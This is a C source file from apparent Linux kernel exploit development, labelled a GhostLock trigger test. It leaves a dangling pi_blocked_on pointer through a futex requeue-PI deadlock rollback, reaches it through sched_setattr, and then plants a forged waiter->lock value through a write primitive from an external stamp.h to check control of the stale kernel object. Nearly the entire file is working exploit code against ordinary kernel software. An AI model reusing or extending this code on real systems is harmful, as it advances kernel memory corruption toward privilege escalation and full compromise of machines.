/* Verify the real GhostLock trigger path: sched_setattr -> rt_mutex_adjust_pi
 * -> rt_mutex_adjust_prio_chain following the dangling pi_blocked_on.
 *
 * After the -EDEADLK rollback, thread T's pi_blocked_on still points at the
 * rt_mutex_waiter on T's own (now popped) kernel stack.  Changing T's nice
 * calls __sched_setscheduler() -> rt_mutex_adjust_pi(T), which reads that
 * pointer.  This is the trigger the reference exploit uses, and unlike a
 * second futex requeue it does not depend on T being wake-able.
 *
 * Safety: with no stamp in place, waiter->lock still holds the live rt_mutex
 * of `target`, so the walk operates on a valid object.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#include "stamp.h"

#define SYS_sched_setattr 274

struct sched_attr_local {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
};

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target, *spare;
static volatile int g_T_tid, g_ready, g_done;

static void on_sig(int s) { (void)s; }

static void *thread_T(void *p)
{
    (void)p;
    g_T_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI, 0, NULL, target, 0);
    while (!g_done)
        sched_yield();
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(30000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    struct sigaction sa = {0};
    sa.sa_handler = on_sig;
    sigaction(SIGUSR1, &sa, NULL);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2; spare = inner + 3;
    *spare = 0;

    int fd = stamp_open();
    unsigned prio_off = CAR_MCAST_PRIO_OFF;
    if (argc > 1) prio_off = (unsigned)strtoul(argv[1], NULL, 0);

    pthread_t T, o;
    pthread_create(&T, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    errno = 0;
    long base = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[tg] deadlock requeue=%ld errno=%d  (T->pi_blocked_on now stale)\n",
           base, errno);

    /* Trigger: change T's nice.  rt_mutex_adjust_pi(T) reads the stale pointer. */
    for (int i = 0; i < 4; i++) {
        struct sched_attr_local a;
        memset(&a, 0, sizeof a);
        a.size = sizeof a;
        a.sched_policy = SCHED_NORMAL;
        a.sched_nice = (i & 1) ? 18 : 19;   /* must actually change */
        errno = 0;
        long r = syscall(SYS_sched_setattr, g_T_tid, &a, 0);
        printf("[tg] sched_setattr(T=%d, nice=%d) -> %ld errno=%d (%s)\n",
               g_T_tid, a.sched_nice, r, errno, strerror(errno));
    }

    /* Same again, but with a stamp in place: waiter->lock <- spare (free lock).
     * If the walk follows the stale pointer it now uses OUR lock. */
    uint8_t payload[CAR_MCAST_LEN_SAFE];
    /* Deliberately poisoned lock: an unmapped, non-canonical kernel address.
     * If the stamp landed on waiter->lock, the walk will raw_spin_trylock()
     * this and the kernel must fault.  A clean survival therefore means the
     * stamp did NOT reach the waiter -- this is a one-bit, unambiguous probe,
     * and it is safe to run here because QEMU is disposable.
     * Pass "safe" as argv[2] to keep the benign lock instead. */
    uint64_t lockval = 0xdead0000dead0000ULL;
    if (argc > 2 && !strcmp(argv[2], "safe"))
        lockval = (uint64_t)(uintptr_t)spare;
    struct fake_waiter fw = { .lock = lockval,
                              .task = 0, .prio = 0, .deadline = 0 };
    stamp_build(payload, &fw, prio_off);
    stamp_fire(fd, payload);
    printf("[tg] stamped waiter->lock <- %#llx, triggering again\n",
           (unsigned long long)lockval);

    struct sched_attr_local a2;
    memset(&a2, 0, sizeof a2);
    a2.size = sizeof a2;
    a2.sched_policy = SCHED_NORMAL;
    a2.sched_nice = 18;
    errno = 0;
    long r2 = syscall(SYS_sched_setattr, g_T_tid, &a2, 0);
    printf("[tg] post-stamp sched_setattr -> %ld errno=%d\n", r2, errno);

    printf("[tg] survived\n");
    return 0;
}
